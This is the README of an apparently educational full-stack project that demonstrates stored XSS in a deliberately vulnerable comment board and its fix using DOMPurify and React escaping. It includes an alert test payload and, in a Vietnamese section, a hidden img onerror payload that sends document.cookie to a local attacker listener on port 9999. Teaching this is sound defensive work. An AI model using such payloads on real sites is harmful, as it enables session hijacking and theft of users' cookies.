# Stored XSS Simulation & Prevention — Comment Board

A full-stack web application (**Node.js / Express + React + Supabase PostgreSQL**) demonstrating a **Stored XSS (Cross-Site Scripting)** vulnerability in Version 1 and how to prevent it using **Defense-in-Depth** in Version 2.

## Project Structure

```
final_project/
├── attacker.js                     # Attacker listener server (port 9999) for cookie theft demo
├── details.md                      # Task specification
├── README.md                       # Setup & usage guide
├── database/
│   └── init.sql                    # Supabase PostgreSQL table schema
├── patches/
│   ├── backend-xss-fix.patch       # Unified diff for backend XSS fix
│   └── frontend-xss-fix.patch      # Unified diff for frontend XSS fix
├── v1-vulnerable/                  # Version 1: Unprotected (Vulnerable to Stored XSS)
│   ├── backend/
│   │   ├── .env
│   │   ├── package.json
│   │   └── server.js
│   └── frontend/
│       ├── .env
│       ├── index.html
│       ├── package.json
│       ├── vite.config.js
│       └── src/
│           ├── App.css
│           ├── App.jsx
│           └── main.jsx
└── v2-secured/                     # Version 2: Patched (XSS Protected)
    ├── backend/
    │   ├── .env
    │   ├── package.json
    │   └── server.js
    └── frontend/
        ├── .env
        ├── index.html
        ├── package.json
        ├── vite.config.js
        └── src/
            ├── App.css
            ├── App.jsx
            └── main.jsx
```

## 1. General Setup

1. **Create the `comments` table in Supabase**:
   Open your Supabase project's **SQL Editor** and run [`database/init.sql`](./database/init.sql).
2. **Configure `.env` files**:
   Fill in your `SUPABASE_URL` and `SUPABASE_KEY` (and `VITE_SUPABASE_URL` / `VITE_SUPABASE_ANON_KEY` if needed) in:
   - `v1-vulnerable/backend/.env` and `v1-vulnerable/frontend/.env`
   - `v2-secured/backend/.env` and `v2-secured/frontend/.env`

## 2. Running Version 1 (Vulnerable)

```bash
# Terminal 1 — Backend (http://localhost:5001)
cd v1-vulnerable/backend
npm install
npm start

# Terminal 2 — Frontend (http://localhost:5173)
cd v1-vulnerable/frontend
npm install
npm run dev
```

**Test Stored XSS**: Submit `<img src=x onerror=alert('XSS')>`. Because the backend stores raw input and the frontend renders it with `dangerouslySetInnerHTML`, the JavaScript alert executes on every page load.

## 3. Running Version 2 (Secured)

```bash
# Terminal 1 — Backend (http://localhost:5002)
cd v2-secured/backend
npm install
npm start

# Terminal 2 — Frontend (http://localhost:5174)
cd v2-secured/frontend
npm install
npm run dev
```

**How XSS is Prevented**:
- **Backend (`dompurify` + `jsdom`)**: Strips all HTML tags and event handlers before saving to Supabase.
- **Frontend (React JSX `{comment.content}`)**: Removes `dangerouslySetInnerHTML` so React automatically escapes any HTML characters into safe text entities.

## 4. Demo đánh cắp Cookie bằng Stored XSS

1. **Khởi động server giả lập phía kẻ tấn công** ở một terminal riêng (cổng `9999`):
   ```bash
   node attacker.js
   ```

2. **Gửi payload đánh cắp cookie** vào ô bình luận:
   ```html
   Bài viết rất hay!
   <img
     src="x"
     style="display:none"
     onerror="fetch('http://localhost:9999/steal?data=' + encodeURIComponent(document.cookie))"
   />
   ```

3. **Kết quả mong đợi**:
   - **Trên `v1-vulnerable`**: Khi bình luận được lưu và hiển thị, trình duyệt thực thi `onerror` và gửi `document.cookie` về `http://localhost:9999/steal`. Terminal đang chạy `node attacker.js` sẽ in ra:
     `[!] [<timestamp>] ĐÃ ĐÁNH CẮP COOKIE NẠN NHÂN: session_id=<48-char-hex-token>`
   - **Trên `v2-secured`**: Backend (`DOMPurify`) loại bỏ thẻ `<img>` và thuộc tính `onerror` trước khi lưu vào database, đồng thời Frontend render bằng `{comment.content}` nên không có request nào được gửi đi và terminal của `attacker.js` không nhận được dữ liệu.
